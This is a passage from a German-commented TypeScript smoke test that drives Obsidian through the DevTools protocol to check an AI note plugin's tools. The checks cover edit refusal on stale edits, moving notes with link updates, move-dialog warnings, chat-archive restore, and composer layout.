      const inhaltA = await cdp.evaluate<string>(`return app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue();`);
      // B: Gegenprobe ohne Aenderung → geschrieben.
      await starte("Model steering");
      const b = (await bestaetige()) as { ok: boolean; content?: string } | null;
      const inhaltB = await cdp.evaluate<string>(`return app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue();`);
      // Was im Editor steht, sichert Obsidian von selbst; gelesen wird die Datei, ohne nachzuhelfen.
      const platteB = await pollUntil<string>(cdp, `const x = await app.vault.adapter.read("Notes/Project plan.md"); return x.includes("Model steering makes") ? x : null;`, 10_000).catch(() => null);
      ok23 = platteB !== null && a?.ok === false && /geändert|changed/.test(a?.error ?? "") && inhaltA.includes("Model control makes") && b?.ok === true && inhaltB.includes("Model steering makes");
      // Die Zeile nennt, WAS gemessen wurde (Model-Zeile in A und B), nicht nur das ok/verweigert-
      // Fazit — ein rotes Ergebnis ohne diese Zeile kostete die dritte Runde eine volle
      // Nachstellung, weil "GESCHRIEBEN, ok true" wie ein bestandener Punkt aussah.
      const zeile = (t: string): string => t.split("\n").find((l) => l.startsWith("Model ")) ?? "(keine Model-Zeile)";
      detail23 = `veraltet: ${a?.ok === false ? "verweigert" : "GESCHRIEBEN"} (${a?.error ?? ""}) · gueltig: ${b?.ok === true ? "geschrieben" : "verweigert"} · A: „${zeile(inhaltA).slice(0, 40)}“ · B: „${zeile(inhaltB).slice(0, 40)}“ · auf der Platte: ${platteB !== null}${b?.content ? ` · ${b.content}` : ""}`;
    } catch (error) {
      detail23 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      // Rueckschreibung ueber den EDITOR (nicht `vault.modify()`, s. Kommentar oben): der
      // root-split Leaf, der die Notiz noch offen haelt, bekommt den Fixture-Text direkt in
      // den Puffer. Nur wenn keiner die Notiz mehr offen haelt, greift der Vault-Fallback.
      await cdp.evaluate(`
        const path = ${JSON.stringify("Notes/Project plan.md")};
        const leaf = app.workspace.getMostRecentLeaf(app.workspace.rootSplit);
        if (leaf && leaf.view?.file?.path === path) {
          leaf.view.editor.setValue(${JSON.stringify(FIXTURE_NOTE)});
        } else {
          const f = app.vault.getFileByPath(path);
          if (f) await app.vault.modify(f, ${JSON.stringify(FIXTURE_NOTE)});
        }
        return true;
      `).catch(() => undefined);
      await cdp.evaluate(`
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].setContextMode(${JSON.stringify(vorherMode)});
        return true;
      `).catch(() => undefined);
      await schliesseDialog(cdp).catch(() => undefined);
    }
    record("23. edit_active_note: veraltete Markierung schreibt nicht, gueltige schreibt (Invariante Vorschau == Inhalt)", ok23, detail23);

    // --- 24. move_note zieht die Wikilinks nach ------------------------------------------
    // DIE Frage, die dieser Punkt existiert um zu beantworten: `fileManager.renameFile` zieht
    // laut Doku die Links verweisender Notizen nach — ob das auch gilt, wenn Obsidians
    // Einstellung „Automatically update internal links" AUS steht, ist aus der Doku nicht zu
    // beantworten. Deshalb wird die Einstellung GEMESSEN und mitprotokolliert, statt sie zu
    // setzen: ein Punkt, der sich seine Vorbedingung selbst herstellt, misst nicht mehr, was
    // der Nutzer erlebt.
    //
    // ⚠️ Gemessen am 2026-09-04, und die erste Fassung dieses Punktes war daran falsch:
    // Obsidian schreibt einen Link nur um, wenn er sonst NICHT MEHR AUFLOEST — und waehlt
    // dabei die kuerzeste eindeutige Form. Ein kurzer `[[Tools]]` bleibt beim Verschieben
    // deshalb voellig unveraendert (er zeigt weiter aufs richtige File, der Dateiname hat
    // sich ja nicht geaendert), waehrend `[[Notes/Tools]]` zu `[[Tools]]` wird — NICHT zu
    // `[[Archiv/Tools]]`. Wer „steht der neue Pfad im Text?" prueft, misst also bei kurzen
    // Links einen Fehlschlag, wo alles richtig ist. Der Punkt prueft deshalb BEIDE Haelften
    // an einer eigens angelegten Probe-Notiz: die Verlinkung bleibt intakt (der kurze Link
    // loest auf den NEUEN Pfad auf) und Obsidian fasst den Text an, wo er es muss.
    let detail24 = "nicht gelaufen";
    let ok24 = false;
    const QUELLE24 = "Notes/Tools.md";
    const ZIEL24 = "Archiv/Tools.md";
    const PROBE24 = "Probe-smoke24.md";
    try {
      const linkOption = await cdp.evaluate<unknown>(
        `return app.vault.getConfig ? app.vault.getConfig("alwaysUpdateLinks") : "unbekannt";`,
      );
      await cdp.evaluate(`
        const alt = app.vault.getFileByPath(${JSON.stringify(PROBE24)});
        if (alt) await app.fileManager.trashFile(alt);
        await app.vault.create(${JSON.stringify(PROBE24)}, "kurz: [[Tools]]\\nmit Pfad: [[Notes/Tools]]\\n");
        return true;
      `);
      // Der Cache muss die frische Notiz kennen, sonst zieht der Rename ihre Links nicht nach.
      const bekannt = await pollUntil<boolean>(cdp, `
        const d = app.metadataCache.getFirstLinkpathDest("Tools", ${JSON.stringify(PROBE24)});
        return d ? d.path === ${JSON.stringify(QUELLE24)} : false;
      `, 8000);
      if (!bekannt) throw new Error("Probe-Notiz kam nicht in den metadataCache");

      await cdp.evaluate(`
        window.__koda24 = null;
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools()
          .run("move_note", { source_path: ${JSON.stringify(QUELLE24)}, destination_path: ${JSON.stringify(ZIEL24)} })
          .then((r) => { window.__koda24 = r; });
        return true;
      `);
      const modal24 = await pollUntil<boolean>(cdp, `return !!document.querySelector(".modal-container .koda-move-paths");`, 8000);
      if (!modal24) throw new Error("Move-Modal erschien nicht");
      await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button.mod-cta") ?? null`);
      const r24 = (await pollUntil<{ ok: boolean; content?: string; error?: string }>(cdp, `return window.__koda24;`, 8000)) ?? null;

      // (a) Verlinkung intakt: der kurze Link zeigt jetzt auf den NEUEN Pfad.
      const loestAuf = await pollUntil<string>(cdp, `
        const d = app.metadataCache.getFirstLinkpathDest("Tools", ${JSON.stringify(PROBE24)});
        return d ? d.path : null;
      `, 8000);
      // (b) Text angefasst, wo noetig: der Pfad-Link nennt "Notes/Tools" nicht mehr.
      const text = await cdp.evaluate<string>(`
        const f = app.vault.getFileByPath(${JSON.stringify(PROBE24)});
        return f ? await app.vault.read(f) : "(fehlt)";
      `);
      const pfadWeg = !text.includes("[[Notes/Tools]]");
      ok24 = r24?.ok === true && loestAuf === ZIEL24 && pfadWeg;
      detail24 = `Werkzeug: ${r24?.ok === true ? "verschoben" : `FEHLER (${r24?.error ?? "?"})`} · kurzer Link loest auf: ${loestAuf ?? "GAR NICHT"} · Pfad-Link im Text: ${pfadWeg ? "angepasst" : "UNVERAENDERT"} („${text.split("\n").filter((l) => l.includes("[[")).join(" | ")}") · alwaysUpdateLinks: ${String(linkOption)}`;
    } catch (error) {
      detail24 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const f = app.vault.getFileByPath(${JSON.stringify(ZIEL24)});
        if (f) await app.fileManager.renameFile(f, ${JSON.stringify(QUELLE24)});
        const probe = app.vault.getFileByPath(${JSON.stringify(PROBE24)});
        if (probe) await app.fileManager.trashFile(probe);
        return true;
      `).catch(() => undefined);
      await schliesseDialog(cdp).catch(() => undefined);
    }
    record("24. move_note verschiebt, die Verlinkung bleibt intakt und Obsidian passt den Text an, wo noetig", ok24, detail24);

    // --- 25. Das Move-Modal nennt die Reichweite -----------------------------------------
    // Der Punkt misst den TEXT im Modal, nicht dass ein Modal kommt: die Backlink-Zahl ist
    // die Information, auf der die Freigabe beruht, und sie wandert durch drei Schichten
    // (metadataCache → Port → Modal). Eine davon still auf 0 zu setzen faellt sonst nicht auf.
    let detail25 = "nicht gelaufen";
    let ok25 = false;
    try {
      await cdp.evaluate(`
        window.__koda25 = null;
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools()
          .run("move_note", { source_path: ${JSON.stringify(QUELLE24)}, destination_path: "Archiv/Tools-x.md" })
          .then((r) => { window.__koda25 = r; });
        return true;
      `);
      const da = await pollUntil<boolean>(cdp, `return !!document.querySelector(".modal-container .koda-move-paths");`, 8000);
      if (!da) throw new Error("Move-Modal erschien nicht");
      const gelesen = await cdp.evaluate<{ pfade: string; hinweis: string; knopf: string }>(`
        const m = document.querySelector(".modal-container");
        return {
          pfade: m.querySelector(".koda-move-paths")?.innerText ?? "",
          hinweis: m.querySelector(".koda-move-note")?.innerText ?? "",
          knopf: m.querySelector(".modal-button-container button.mod-cta")?.innerText ?? "",
        };
      `);
      // Abbrechen: dieser Punkt misst die Anzeige, er soll nichts verschieben.
      await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:first-child") ?? null`);
      const nenntBeide = gelesen.pfade.includes(QUELLE24) && gelesen.pfade.includes("Archiv/Tools-x.md");
      const nenntZahl = /\b2\b/.test(gelesen.hinweis);
      const nochDa = await cdp.evaluate<boolean>(`return app.vault.getFileByPath(${JSON.stringify(QUELLE24)}) !== null;`);
      ok25 = nenntBeide && nenntZahl && nochDa;
      detail25 = `Pfade: ${nenntBeide ? "beide genannt" : `UNVOLLSTAENDIG („${gelesen.pfade.replace(/\n/g, " / ")}")`} · Reichweite: „${gelesen.hinweis}" ${nenntZahl ? "(2 erwartet, genannt)" : "(2 ERWARTET, FEHLT)"} · Knopf: „${gelesen.knopf}" · nach Abbruch am alten Ort: ${nochDa ? "ja" : "NEIN"}`;
    } catch (error) {
      detail25 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await schliesseDialog(cdp).catch(() => undefined);
    }
    record("25. Das Move-Modal nennt beide Pfade und die Zahl der verweisenden Notizen", ok25, detail25);

    // --- 109. Das Move-Modal nennt für Memory.md die Folge (Welle 28, K1) ---------------------------------------------------
    // `<Koda>/Memory.md` ist die eine Datei, die der Prompt unter genau diesem Namen liest: verschoben oder umbenannt verschwindet das
    // Gedächtnis daraus. Das Modal zeigt dafür zusätzlich zu den Pfaden die Zeile „Künftig: …“ (`koda-effect`). Gegenprobe: eine andere
    // Koda-Datei, die aus dem Ordner hinaus soll, fragt ebenfalls, trägt aber keine Zeile. Beide Läufe brechen im Modal ab (nichts wird
    // verschoben); das Bild des ersten Modals entsteht hell und dunkel in /tmp/w28-shots/.
    const P109 = PUNKTE.find((n) => n.startsWith("109. "))!;
    let detail109 = "nicht gelaufen";
    let ok109 = false;
    const MEMORY109 = "Koda/Memory.md";
    const ANDERE109 = "Koda/wegwerf-smoke109.md";
    let themaVorher109: unknown = null;
    try {
      themaVorher109 = await cdp.evaluate<unknown>(`return app.vault.getConfig ? app.vault.getConfig("theme") : null;`);
      await cdp.evaluate(`
        const alt = app.vault.getFileByPath(${JSON.stringify(ANDERE109)});
        if (alt) await app.fileManager.trashFile(alt);
        await app.vault.create(${JSON.stringify(ANDERE109)}, "wegwerf");
        return true;
      `);
      const lies = `
        const m = document.querySelector(".modal-container");
        return {
          pfade: m.querySelector(".koda-move-paths")?.innerText ?? "",
          effekt: m.querySelector(".koda-effect")?.innerText ?? null,
          hinweis: m.querySelector(".koda-move-note")?.innerText ?? "",
          dunkel: document.body.classList.contains("theme-dark"),
        };`;
      type Modal109 = { pfade: string; effekt: string | null; hinweis: string; dunkel: boolean };
      const frage = async (quelle: string, ziel: string): Promise<Modal109> => {
        await cdp.evaluate(`
          window.__koda109 = null;
          app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools()
            .run("move_note", { source_path: ${JSON.stringify(quelle)}, destination_path: ${JSON.stringify(ziel)} })
            .then((r) => { window.__koda109 = r; });
          return true;`);
        const da = await pollUntil<boolean>(cdp, `return !!document.querySelector(".modal-container .koda-move-paths");`, 8000);
        if (!da) throw new Error(`Move-Modal für ${quelle} erschien nicht`);
        return cdp.evaluate<Modal109>(lies);
      };
      const abbrechen = async (): Promise<void> => {
        await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:first-child") ?? null`);
        await pollUntil<unknown>(cdp, `return window.__koda109;`, 8000);
      };

      // Fall 1: Memory.md → Umbenennen im Koda-Ordner
      const memo = await frage(MEMORY109, "Koda/Gedaechtnis-smoke109.md");
      mkdirSync("/tmp/w28-shots", { recursive: true });
      const bilder: string[] = [];
      for (const dunkel of [false, true]) {
        await cdp.evaluate(`app.vault.setConfig("theme", ${dunkel ? '"obsidian"' : '"moonstone"'}); app.workspace.trigger("css-change"); return true;`);
        await new Promise((r) => setTimeout(r, 400));
        const jetzt = await cdp.evaluate<boolean>(`return document.body.classList.contains("theme-dark");`);
        const box = await boxOf(cdp, ".modal-container .modal");
        const png = await capture(cdp, box ?? undefined);
        const datei = `/tmp/w28-shots/move-memory-${dunkel ? "dunkel" : "hell"}.png`;
        writeFileSync(datei, png);
        bilder.push(`${dunkel ? "dunkel" : "hell"}${jetzt === dunkel ? "" : " (Thema nicht erreicht)"}`);
      }
      await abbrechen();
      // Fall 2: Gegenprobe, andere Koda-Datei aus dem Ordner hinaus: Modal ohne Zeile
      const andere = await frage(ANDERE109, "Projekte-smoke109/wegwerf.md");
      await abbrechen();
      const nochDa = await cdp.evaluate<boolean>(`return app.vault.getFileByPath(${JSON.stringify(MEMORY109)}) !== null && app.vault.getFileByPath(${JSON.stringify(ANDERE109)}) !== null;`);
      const satz = /no longer be read into the prompt|nicht mehr in den Prompt/;
      const memoOk = memo.effekt !== null && satz.test(memo.effekt) && /From now on|Künftig/.test(memo.effekt) && memo.pfade.includes(MEMORY109);
      ok109 = memoOk && andere.effekt === null && nochDa;
      detail109 = `Memory.md: Zeile ${memo.effekt === null ? "FEHLT" : `„${memo.effekt.replace(/\s+/g, " ")}“`} · Pfade genannt: ${memo.pfade.includes(MEMORY109)} · Gegenprobe (andere Koda-Datei, Modal erschien): Zeile ${andere.effekt === null ? "fehlt (richtig)" : `„${andere.effekt}“ (FALSCH)`} · nichts verschoben: ${nochDa} · Bilder ${bilder.join(", ")}`;
    } catch (error) {
      detail109 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        ${themaVorher109 === null ? "" : `app.vault.setConfig("theme", ${JSON.stringify(themaVorher109)}); app.workspace.trigger("css-change");`}
        const rest = app.vault.getFileByPath(${JSON.stringify(ANDERE109)});
        if (rest) await app.fileManager.trashFile(rest);
        return true;
      `).catch(() => undefined);
      await schliesseDialog(cdp).catch(() => undefined);
    }
    record(P109, ok109, detail109);

    // --- 110/111. Verlauf vergangener Chats (Welle 29, Kit `chat-archive`, Payload koda-log/1) ------------------------------
    // 110: bei Aufbewahrung über 0 legt „Neues Gespräch“ das Gespräch als `.json` im Chat-Ordner ab, ohne Rückfrage; der Befehl „Open past chats…“ öffnet den Dialog, der Eintrag
    // steht darin, und ein Klick stellt das Gespräch wieder her — samt Arbeit aus der Sitzungs-Marke. 111 (Gegenprobe): bei Aufbewahrung 0 fragt Neu zurück, legt nichts ab, und
    // der Befehl ist nicht verfügbar. Der Ordner liegt im Staging-Vault und wird danach entfernt.
    const P110 = PUNKTE.find((n) => n.startsWith("110. "))!;
    const P111 = PUNKTE.find((n) => n.startsWith("111. "))!;
    const ORDNER110 = "Smoke110-Chats";
    let detail110 = "nicht gelaufen";
    let ok110 = false;
    let detail111 = "nicht gelaufen";
    let ok111 = false;
    const einstellungen110 = await cdp.evaluate<{ keep: number; folder: string }>(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; return { keep: p.settings.chatKeep, folder: p.settings.chatFolder };`);
    const raeume110 = async (): Promise<void> => { await cdp.evaluate(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      p.settings.chatKeep = ${einstellungen110.keep}; p.settings.chatFolder = ${JSON.stringify(einstellungen110.folder)};
      await p.saveSettings();
      if (await app.vault.adapter.exists(${JSON.stringify(ORDNER110)})) await app.vault.adapter.rmdir(${JSON.stringify(ORDNER110)}, true);
      await p.newChat();
      return true;`).catch(() => undefined); };
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (await app.vault.adapter.exists(${JSON.stringify(ORDNER110)})) await app.vault.adapter.rmdir(${JSON.stringify(ORDNER110)}, true);
        p.settings.chatFolder = ${JSON.stringify(ORDNER110)}; p.settings.chatKeep = 5;
        await p.saveSettings();
        await p.newChat();
        const sitzung = JSON.parse(JSON.stringify(p.session)); sitzung.arbeit = "Smoke-Arbeit-110";
        p.chatLog.push({ kind: "session", at: new Date().toISOString(), state: sitzung }, { role: "user", content: "SMOKE-110 Frage" }, { role: "assistant", content: "SMOKE-110 Antwort" });
        await p.store.appendMessages(p.chatLog);
        p.views()[0].renderLog();
        return true;`);
      const vor = await cdp.evaluate<{ neuFrei: boolean }>(`const b = document.querySelector(".koda-root .koda-new"); return { neuFrei: !!b && !b.disabled };`);
      // Neu ueber die Ansicht (der Weg des Knopfes): kein Modal, das Gespraech ist abgelegt und geleert.
      await cdp.evaluate(`window.__koda110 = false; app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].views()[0].askNewChat().then(() => { window.__koda110 = true; }); return true;`);
      const fertig = await pollUntil<boolean>(cdp, `return window.__koda110 === true ? true : null;`, 8000).catch(() => null);
      const modalOffen = await cdp.evaluate<boolean>(`return !!document.querySelector(".modal-container .modal-button-container");`);
      const datei = await cdp.evaluate<{ n: number; inhalt: string; laenge: number }>(`
        const l = await app.vault.adapter.list(${JSON.stringify(ORDNER110)}).catch(() => ({ files: [] }));
        const f = l.files.filter((x) => x.endsWith(".json"));
        const inhalt = f.length > 0 ? await app.vault.adapter.read(f[0]) : "";
        return { n: f.length, inhalt, laenge: app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].chatLog.length };`);
      const befehl = await cdp.evaluate<boolean>(`return app.commands.commands[${JSON.stringify(PLUGIN_ID + ":open-past-chats")}]?.checkCallback?.(true) === true;`);
      await cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":open-past-chats")}); return true;`);
      const eintrag = await pollUntil<string>(cdp, `const e = document.querySelector(".prompt .suggestion-item, .modal-container .suggestion-item"); return e ? e.innerText : null;`, 8000).catch(() => null);
      if (eintrag !== null) await clickReal(cdp, `document.querySelector(".prompt .suggestion-item, .modal-container .suggestion-item") ?? null`);
      const zurueck = await pollUntil<{ frage: boolean; arbeit: string | null; imChat: boolean }>(cdp, `
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const frage = p.chatLog.some((e) => e.role === "user" && e.content === "SMOKE-110 Frage");
        return frage ? { frage, arbeit: p.session.arbeit, imChat: document.querySelector(".koda-root .koda-log")?.innerText.includes("SMOKE-110 Antwort") === true } : null;`, 8000).catch(() => null);
      ok110 = vor.neuFrei && fertig === true && !modalOffen && datei.n === 1 && datei.inhalt.includes("SMOKE-110 Frage") && datei.inhalt.includes("koda-log/1") && datei.laenge === 0 &&
        befehl && eintrag !== null && /SMOKE-110 Frage/.test(eintrag) && zurueck !== null && zurueck.arbeit === "Smoke-Arbeit-110" && zurueck.imChat;
      detail110 = `Neu frei vor dem Klick: ${vor.neuFrei} · Modal bei Neu: ${modalOffen} (soll nein) · Dateien im Ordner: ${datei.n}, Payload koda-log/1 mit Frage: ${datei.inhalt.includes("koda-log/1") && datei.inhalt.includes("SMOKE-110 Frage")} · Gespraech danach: ${datei.laenge} Eintraege · Befehl verfuegbar: ${befehl} · Dialog-Eintrag „${(eintrag ?? "—").replace(/\s+/g, " ")}“ · wiederhergestellt: ${JSON.stringify(zurueck)}`;
    } catch (error) {
      detail110 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await schliesseDialog(cdp).catch(() => undefined);
      await raeume110();
    }
    record(P110, ok110, detail110);
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.chatFolder = ${JSON.stringify(ORDNER110)}; p.settings.chatKeep = 0;
        await p.saveSettings();
        await p.newChat();
        p.chatLog.push({ role: "user", content: "SMOKE-111 Frage" }, { role: "assistant", content: "SMOKE-111 Antwort" });
        p.views()[0].renderLog();
        window.__koda111 = false; p.views()[0].askNewChat().then(() => { window.__koda111 = true; });
        return true;`);
      const titel = await pollUntil<string>(cdp, `const t = document.querySelector(".modal-container .modal-title"); return t ? t.textContent : null;`, 8000).catch(() => null);
      await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:first-child") ?? null`);
      await pollUntil<boolean>(cdp, `return window.__koda111 === true ? true : null;`, 8000).catch(() => null);
      const lage = await cdp.evaluate<{ kept: number; ordner: boolean; befehl: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return { kept: p.chatLog.length, ordner: await app.vault.adapter.exists(${JSON.stringify(ORDNER110)}), befehl: app.commands.commands[${JSON.stringify(PLUGIN_ID + ":open-past-chats")}]?.checkCallback?.(true) === true };`);
      ok111 = titel !== null && /Gespräch verwerfen|Discard this conversation/.test(titel) && lage.kept === 2 && !lage.ordner && !lage.befehl;
      detail111 = `Rueckfrage „${titel ?? "—"}“ · Abbruch laesst ${lage.kept} Eintraege stehen · Ordner angelegt: ${lage.ordner} (soll nein) · Befehl „Open past chats…“ verfuegbar: ${lage.befehl} (soll nein)`;
    } catch (error) {
      detail111 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await schliesseDialog(cdp).catch(() => undefined);
      await raeume110();
    }
    record(P111, ok111, detail111);

    // --- 112/113. Der Composer (Welle 29): Aufbau und Zustaende der Knopfreihe ----------------------------------------------
    // 112 (Zustand mit Gespraech, Verlauf an, im Lauf): Modellzeile als ERSTES Kind des Composers, danach Eingabe, Knopfreihe (Neu, Verlauf), Modus, Senden; Neu frei, Verlauf sichtbar, Stopp ersetzt Senden.
    // 113 (Gegenprobe, leer, Verlauf aus, kein Lauf): Neu gesperrt, Verlauf ausgeblendet, Stopp ausgeblendet. Gemessen wird sichtbar/gesperrt, nicht Existenz.
    const P112 = PUNKTE.find((n) => n.startsWith("112. "))!;
    const P113 = PUNKTE.find((n) => n.startsWith("113. "))!;
    const lageJs = `
      const sichtbar = (e) => { if (!e) return false; const r = e.getBoundingClientRect(); return r.width > 0 && r.height > 0; };
      const c = document.querySelector(".koda-root .koda-input-bar");
      // Das „/“-Menue (Kit textarea-suggest) haengt ein eigenes Element neben die Eingabe; es gehoert nicht zur Anordnung und bleibt draussen.
      const kinder = c ? [...c.children].map((k) => k.className.split(" ").find((x) => /^(okit-model-bar|koda-input|koda-buttons-start|koda-mode|koda-send|koda-stop)$/.test(x)) ?? "").filter((x) => x !== "") : [];
      const neu = c?.querySelector(".koda-new"), verlauf = c?.querySelector(".koda-archive"), senden = c?.querySelector(".koda-send"), stopp = c?.querySelector(".koda-stop");
      return { kinder, neuSichtbar: sichtbar(neu), neuGesperrt: !!neu?.disabled, verlaufSichtbar: sichtbar(verlauf), sendenSichtbar: sichtbar(senden), stoppSichtbar: sichtbar(stopp), kopf: !!document.querySelector(".koda-root .koda-header") };`;
    type Lage112 = { kinder: string[]; neuSichtbar: boolean; neuGesperrt: boolean; verlaufSichtbar: boolean; sendenSichtbar: boolean; stoppSichtbar: boolean; kopf: boolean };
    let detail112 = "nicht gelaufen";
    let ok112 = false;
    let detail113 = "nicht gelaufen";
    let ok113 = false;
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.chatFolder = ${JSON.stringify(ORDNER110)}; p.settings.chatKeep = 5;
        await p.saveSettings(); p.syncChatArchive();
        await p.newChat();
        p.chatLog.push({ role: "user", content: "SMOKE-112 Frage" }, { role: "assistant", content: "SMOKE-112 Antwort" });
        p.views()[0].renderLog();
        return true;`);
      await new Promise((r) => setTimeout(r, 300));
      const ruhe = await cdp.evaluate<Lage112>(lageJs);
      await cdp.evaluate(`app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].busy = true; app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].views()[0].activity({ kind: "ask" }); return true;`);
      const imLauf = await cdp.evaluate<Lage112>(lageJs);
      await cdp.evaluate(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; p.busy = false; p.views()[0].activity({ kind: "done" }); return true;`);
      const erwartet = ["okit-model-bar", "koda-input", "koda-buttons-start", "koda-mode", "koda-send", "koda-stop"];
      ok112 = JSON.stringify(ruhe.kinder) === JSON.stringify(erwartet) && ruhe.neuSichtbar && !ruhe.neuGesperrt && ruhe.verlaufSichtbar && ruhe.sendenSichtbar && !ruhe.stoppSichtbar && !ruhe.kopf &&
        imLauf.neuGesperrt && imLauf.stoppSichtbar && !imLauf.sendenSichtbar;
      detail112 = `Kinder ${ruhe.kinder.join(" > ")} · Ruhe: Neu ${ruhe.neuSichtbar ? (ruhe.neuGesperrt ? "gesperrt" : "frei") : "unsichtbar"}, Verlauf ${ruhe.verlaufSichtbar}, Senden ${ruhe.sendenSichtbar}, Stopp ${ruhe.stoppSichtbar} · im Lauf: Neu ${imLauf.neuGesperrt ? "gesperrt" : "frei"}, Senden ${imLauf.sendenSichtbar}, Stopp ${imLauf.stoppSichtbar} · Kopfzeile ${ruhe.kopf}`;
    } catch (error) {
      detail112 = `Abbruch: ${errorMessage(error)}`;
    }
    record(P112, ok112, detail112);
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.chatKeep = 0; await p.saveSettings(); p.syncChatArchive();
        await p.newChat();
        return true;`);
      await new Promise((r) => setTimeout(r, 300));
      const leer = await cdp.evaluate<Lage112>(lageJs);
      ok113 = leer.neuSichtbar && leer.neuGesperrt && !leer.verlaufSichtbar && leer.sendenSichtbar && !leer.stoppSichtbar;
      detail113 = `leer, Verlauf aus, kein Lauf: Neu ${leer.neuSichtbar ? (leer.neuGesperrt ? "gesperrt" : "frei") : "unsichtbar"} · Verlauf-Knopf sichtbar ${leer.verlaufSichtbar} (soll nein) · Senden ${leer.sendenSichtbar} · Stopp ${leer.stoppSichtbar} (soll nein)`;
    } catch (error) {
      detail113 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await raeume110();
    }
    record(P113, ok113, detail113);

    // --- 114/115. Kompakter Composer (Welle 29, Kit 0.74.0 von Hand nachgebaut) ---------------------------------------------
    // 114: unter 640 px Fensterhoehe und ab 20 em Breite des Chats steht Senden NEBEN der Eingabe, die Knopfreihe samt Modellzeile darunter, und das Modus-Dropdown entfaellt.
    // 115 (Gegenprobe): bei 800 px Hoehe gilt das nicht. Die Seitenleiste wird auf 420 px gezogen (der Container braucht 20 em = 320 px; die Standardbreite reicht nicht). Gemessen mit der Emulation der
    // Fenstergroesse; sie wird danach geloescht.
    const P114 = PUNKTE.find((n) => n.startsWith("114. "))!;
    const P115 = PUNKTE.find((n) => n.startsWith("115. "))!;
    const geomJs = `
      const r = (s) => { const e = document.querySelector(s); if (!e) return null; const b = e.getBoundingClientRect(); return b.width === 0 && b.height === 0 ? null : { y: b.y, h: b.height, x: b.x, w: b.width, bottom: b.bottom, right: b.right }; };
      const eingabe = r(".koda-root .koda-input"), senden = r(".koda-root .koda-send"), neu = r(".koda-root .koda-new"), zeile = r(".koda-root .okit-model-bar"), modus = r(".koda-root .koda-mode");
      const beside = !!eingabe && !!senden && senden.y < eingabe.bottom && senden.bottom > eingabe.y;
      const neuUnter = !!eingabe && !!neu && neu.y >= eingabe.bottom - 1;
      const zeileUnter = !!eingabe && !!zeile && zeile.y >= eingabe.bottom - 1;
      const breite = document.querySelector(".koda-root")?.getBoundingClientRect().width ?? 0;
      return { beside, neuUnter, zeileUnter, modusDa: !!modus, breite, hoehe: innerHeight };`;
    type Geom = { beside: boolean; neuUnter: boolean; zeileUnter: boolean; modusDa: boolean; breite: number; hoehe: number };
    let detail114 = "nicht gelaufen";
    let ok114 = false;
    let detail115 = "nicht gelaufen";
    let ok115 = false;
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (p.views().length === 0) await p.activateView();
        app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
        const dock = document.querySelector(".workspace-split.mod-right-split"); if (dock) { window.__dock114 = dock.style.width; dock.style.width = "420px"; }
        return true;`);
      await cdp.send("Emulation.setDeviceMetricsOverride", { width: 1280, height: 600, deviceScaleFactor: 1, mobile: false });
      await new Promise((r) => setTimeout(r, 800));
      const klein = await cdp.evaluate<Geom>(geomJs);
      await cdp.send("Emulation.setDeviceMetricsOverride", { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false });
      await new Promise((r) => setTimeout(r, 800));
      const gross = await cdp.evaluate<Geom>(geomJs);
      ok114 = klein.beside && klein.neuUnter && klein.zeileUnter && !klein.modusDa && klein.breite >= 320;
      detail114 = `Chat ${Math.round(klein.breite)} px breit, Fenster ${klein.hoehe} px hoch: Senden neben der Eingabe ${klein.beside} · Neu darunter ${klein.neuUnter} · Modellzeile darunter ${klein.zeileUnter} · Modus-Dropdown da ${klein.modusDa} (soll nein)`;
      ok115 = !gross.beside && gross.neuUnter && gross.modusDa && gross.breite >= 320;
      detail115 = `Chat ${Math.round(gross.breite)} px breit, Fenster ${gross.hoehe} px hoch: Senden neben der Eingabe ${gross.beside} (soll nein) · Modus-Dropdown da ${gross.modusDa} (soll ja)`;
    } catch (error) {
      detail114 = `Abbruch: ${errorMessage(error)}`;
      detail115 = detail114;
    } finally {
      await cdp.send("Emulation.clearDeviceMetricsOverride").catch(() => undefined);
      await cdp.evaluate(`const dock = document.querySelector(".workspace-split.mod-right-split"); if (dock) dock.style.width = window.__dock114 ?? ""; return true;`).catch(() => undefined);
    }
    record(P114, ok114, detail114);
    record(P115, ok115, detail115);

    // --- 116-120. Handy-Tab, Host-Markierung des Kits und Zustandszeile am Handy (Welle 30, obsidian-kit 0.76.1) --------------------------------
